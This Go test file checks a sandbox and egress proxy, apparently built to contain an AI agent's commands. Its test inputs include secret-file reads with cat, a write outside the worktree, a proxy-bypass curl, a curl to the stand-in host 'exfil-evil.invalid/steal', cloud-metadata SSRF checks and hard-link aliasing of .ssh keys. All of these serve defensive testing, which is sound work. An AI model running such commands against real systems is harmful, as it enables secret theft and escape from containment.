package tools

import (
	"context"
	"fmt"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"
)

func TestSandboxSeatbeltAndEgressProxyContainment(t *testing.T) {
	// 1. Start mock upstream server + LeanRein loopback Egress Proxy
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte("ALLOWLISTED_UPSTREAM_OK"))
	}))
	defer upstream.Close()
	upAddr := upstream.Listener.Addr().String()

	audit := NewEgressAuditRing(16)
	egressMode := "cloud_allowed"
	proxy := &EgressProxy{
		Audit: audit,
		Policy: func() (string, string, string, error) {
			return egressMode, "standard", ".github.com,allow.example", nil
		},
		LookupIP: func(_ context.Context, _ string) ([]netip.Addr, error) {
			return []netip.Addr{netip.MustParseAddr("93.184.216.34")}, nil
		},
		DialTarget: func(ctx context.Context, network, _ string) (net.Conn, error) {
			var d net.Dialer
			return d.DialContext(ctx, network, upAddr)
		},
	}
	if err := proxy.Start(); err != nil {
		t.Fatal(err)
	}
	defer proxy.Close()

	caps := ProbeSandboxCapabilities()
	if !caps.FilesystemIsolation || !caps.LoopbackProxyBridge {
		t.Skipf("OS sandbox with loopback proxy bridge unavailable on %s: %+v", runtime.GOOS, caps)
	}

	ctx := context.Background()
	wtDir := t.TempDir()
	outsideDir := t.TempDir()

	// Seed workspace secrets (.env, secrets/token.txt, cert.pem) + clean file
	_ = os.WriteFile(filepath.Join(wtDir, ".env"), []byte("TOP_SECRET_ENV=1\n"), 0o600)
	_ = os.MkdirAll(filepath.Join(wtDir, "secrets"), 0o700)
	_ = os.WriteFile(filepath.Join(wtDir, "secrets", "api.txt"), []byte("VAULT_KEY\n"), 0o600)
	_ = os.WriteFile(filepath.Join(wtDir, "tls.key"), []byte("PRIVATE_KEY\n"), 0o600)
	_ = os.WriteFile(filepath.Join(wtDir, "readme.txt"), []byte("PUBLIC_OK\n"), 0o644)

	// (A) Secret read inside worktree (.env, secrets/api.txt, tls.key) MUST 100% FAIL!
	for _, secretRel := range []string{".env", "secrets/api.txt", "tls.key"} {
		res, err := RunSandboxed(ctx, SandboxSpec{
			WorktreeDir: wtDir,
			Command:     []string{"/bin/cat", secretRel},
		})
		if err != nil {
			t.Fatalf("sandbox launch error: %v", err)
		}
		if res.ExitCode == 0 || strings.Contains(res.Stdout, "SECRET") || strings.Contains(res.Stdout, "KEY") {
			t.Fatalf("SECURITY BREACH: sandbox allowed reading %s: exit=%d out=%q", secretRel, res.ExitCode, res.Stdout)
		}
	}

	// (B) Writing OUTSIDE isolated worktree MUST 100% FAIL, while writing INSIDE worktree SUCCEEDS!
	outsideFile := filepath.Join(outsideDir, "escaped.txt")
	resOut, err := RunSandboxed(ctx, SandboxSpec{
		WorktreeDir: wtDir,
		Command:     []string{"/bin/sh", "-c", fmt.Sprintf("echo pwn > %q", outsideFile)},
	})
	if err != nil || resOut.ExitCode == 0 {
		t.Fatalf("SECURITY BREACH: sandbox allowed write outside worktree: err=%v res=%+v", err, resOut)
	}
	resIn, err := RunSandboxed(ctx, SandboxSpec{
		WorktreeDir: wtDir,
		Command:     []string{"/bin/sh", "-c", "cat readme.txt && echo WRITTEN_OK > inside.txt"},
		ExtraEnv:    []string{"CUSTOM_FLAG=kept"},
	})
	if err != nil || resIn.ExitCode != 0 || !strings.Contains(resIn.Stdout, "PUBLIC_OK") {
		t.Fatalf("expected clean inside-worktree read/write to succeed: err=%v res=%+v", err, resIn)
	}

	// (C) Direct network connection bypassing Egress Proxy MUST 100% FAIL in kernel Seatbelt!
	resDirect, err := RunSandboxed(ctx, SandboxSpec{
		WorktreeDir:     wtDir,
		EgressProxyPort: proxy.Port(),
		Command:         []string{"/usr/bin/curl", "--noproxy", "*", "-sS", "--max-time", "3", "http://" + upAddr},
	})
	if err != nil || resDirect.ExitCode == 0 {
		t.Fatalf("SECURITY BREACH: sandbox allowed direct network bypass around Egress Proxy! res=%+v", resDirect)
	}

	// (D) Outbound request VIA Egress Proxy to allowlisted domain SUCCEEDS, non-allowlisted domain FAILS (403 + recorded in Audit)!
	resAllowed, err := RunSandboxed(ctx, SandboxSpec{
		WorktreeDir:     wtDir,
		EgressProxyPort: proxy.Port(),
		Timeout:         10 * time.Second,
		Command:         []string{"/usr/bin/curl", "-sS", "-f", "http://allow.example/test"},
	})
	if err != nil || resAllowed.ExitCode != 0 || !strings.Contains(resAllowed.Stdout, "ALLOWLISTED_UPSTREAM_OK") {
		t.Fatalf("expected allowlisted proxy request to succeed: err=%v res=%+v", err, resAllowed)
	}

	resBlocked, err := RunSandboxed(ctx, SandboxSpec{
		WorktreeDir:     wtDir,
		EgressProxyPort: proxy.Port(),
		Timeout:         10 * time.Second,
		Command:         []string{"/usr/bin/curl", "-sS", "-f", "http://exfil-evil.invalid/steal"},
	})
	if err != nil || resBlocked.ExitCode == 0 {
		t.Fatalf("expected non-allowlisted domain to fail 403 via Egress Proxy: res=%+v", resBlocked)
	}
	denied := SuggestAllowedDomains(audit.Recent())
	if len(denied) != 1 || denied[0] != "exfil-evil.invalid" {
		t.Fatalf("expected exfil-evil.invalid in EgressAuditRing, got %v", denied)
	}

	// (E) SSRF to cloud metadata IP 169.254.169.254 blocked even if added to allowed list
	if !IsBlockedSSRFIP(net.ParseIP("169.254.169.254")) || !IsBlockedSSRFIP(net.ParseIP("127.0.0.1")) {
		t.Fatal("SSRF IP blocker failed on metadata/loopback IP")
	}

	// (F) Downgrading project egress to loopback_only blocks even allowlisted external domains!
	egressMode = "loopback_only"
	resDowngraded, _ := RunSandboxed(ctx, SandboxSpec{
		WorktreeDir:     wtDir,
		EgressProxyPort: proxy.Port(),
		Command:         []string{"/usr/bin/curl", "-sS", "-f", "http://allow.example/test"},
	})
	if resDowngraded.ExitCode == 0 {
		t.Fatal("expected loopback_only posture to block allowlisted external domain")
	}
}

// Linux bind mounts must also prevent creation of a new writable alias
// after the host-side scan. The original secret/protected inode must survive.
func TestIssue208LinksInsideBubblewrap(t *testing.T) {
	if runtime.GOOS != "linux" || !ProbeSandboxCapabilities().FilesystemIsolation {
		t.Skip("requires bubblewrap")
	}
	root := t.TempDir()
	for _, name := range []string{".env", ".ssh/id", ".git/config", "ci/trust_core.paths"} {
		src := filepath.Join(root, name)
		if err := os.MkdirAll(filepath.Dir(src), 0700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(src, []byte("original"), 0600); err != nil {
			t.Fatal(err)
		}
		res, err := RunSandboxed(context.Background(), SandboxSpec{WorktreeDir: root, Command: []string{"/bin/sh", "-c", `command -v ln >/dev/null || exit 2
    if ln "$1" alias; then exit 1; fi
    test ! -e alias`, "sh", name}})
		if err != nil || res.ExitCode != 0 {
			t.Fatalf("%s: %v %+v", name, err, res)
		}
		if b, err := os.ReadFile(src); err != nil || string(b) != "original" {
			t.Fatal(name, err)
		}
	}
}
